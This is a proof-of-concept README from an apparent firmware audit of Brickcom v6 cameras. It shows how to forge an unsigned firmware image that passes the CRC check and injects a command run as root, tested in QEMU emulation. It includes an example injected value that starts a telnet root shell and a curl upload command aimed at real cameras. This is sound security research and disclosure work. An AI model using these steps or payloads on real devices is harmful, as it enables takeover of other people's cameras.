# B06-04 PoC — Brickcom v6 Series Cameras, unsigned firmware update + root command injection

All scripts use the Python standard library only (`python3 -I`), except `unsquashfs`
(`~/.conda/envs/iotverify/bin`, read-only extraction) and `qemu-system-arm`/`curl`.
Everything is written inside `<report_dir>/_work/`; delete `_work/` afterwards.
The firmware file is only read.

## 1. Unpack (read-only)

```sh
cd <report_dir>; mkdir -p _work/poc
FW=~/FirmwareUpdateAudit/downloads/batch_06/brickcom/FW_Brickcom.img
sha256sum "$FW"            # bc6e4cee983eacaf5a3de2bf2124f981dd5f1fb8be26f4f9349c3b5564c5cba8
dd if="$FW" of=_work/rootfs.sqfs bs=1 skip=5105344 count=12945044     # squashfs @0x4DE6C0
~/.conda/envs/iotverify/bin/unsquashfs -d _work/squashfs-root -no-xattrs _work/rootfs.sqfs
```

## 2. Static evidence

```sh
python3 -I poc/make_poc.py parse "$FW"            # header, sub-images, CRC-32 re-computed
python3 -I poc/disasm.py _work/squashfs-root/lib/libfwupgrade.so 1f78+404   # deal_extraction_file
python3 -I poc/disasm.py _work/squashfs-root/lib/libfwupgrade.so 148c+234   # take_sub_file_from_fw
python3 -I poc/disasm.py _work/squashfs-root/lib/libfwupgrade.so 23bc+68c   # fw_upgrade
```

## 3. Build the images (no secret needed)

```sh
python3 -I poc/make_poc.py forge  _work/poc/poc_fw.img
python3 -I poc/make_poc.py break  _work/poc/poc_fw.img _work/poc/poc_badcrc.img
python3 -I poc/make_poc.py tamper "$FW" _work/poc/vendor_tampered.img
# optional: another command (<= 31 bytes, no '/', single path component): --inject 'a;telnetd -p1337 -l sh;#'
```

## 4. Full-system emulation (one VM, ~80 s)

```sh
bash poc/build_initramfs.sh "$PWD/_work/squashfs-root" "$FW" "$PWD/_work/poc" "$PWD/_work/lab"
mkdir -p _work/poc_run
python3 -I poc/emu_poc.py --initrd _work/lab/root.cpio --poc-img "$PWD/_work/poc/poc_fw.img" \
    --out "$PWD/_work/poc_run/run1" --max-wait 200 > _work/poc_run/run1.driver.log
```

`_work/poc_run/run1/guest.log` is the guest transcript, `probes.txt`/`run.json` the HTTP probes
against the vendor `mini_httpd`, `console.log` the serial console, `qemu.cmd` the exact QEMU
command line. Expected (see `../emulation_evidence/poc_fullsystem/transcript.txt`):
`CRC Error` for `poc_badcrc.img`; `CRC check :passed`, `system() -> flashcp -v /tmp/a` and
`uid=0(bR1Ckc0MLpCa3) gid=0(root)` in `/tmp/pwned` for `poc_fw.img` and `vendor_tampered.img`.

## 5. Screenshots

```sh
python3 -I poc/make_shots.py "$PWD"     # image/1..5 from ../emulation_evidence/poc_fullsystem/
rm -f image/*.html                      # side files of tools/shot/shot.py
```

## On a real device (not executed here)

Web (admin account): `curl -u admin:<password> -F "file=@poc_fw.img"
http://<camera>/cgi-bin/upgradeFirmware.cgi` (form target in
`web/html/firmware_upgrade_config.html:313`). This writes attacker data to flash; use a test device only.
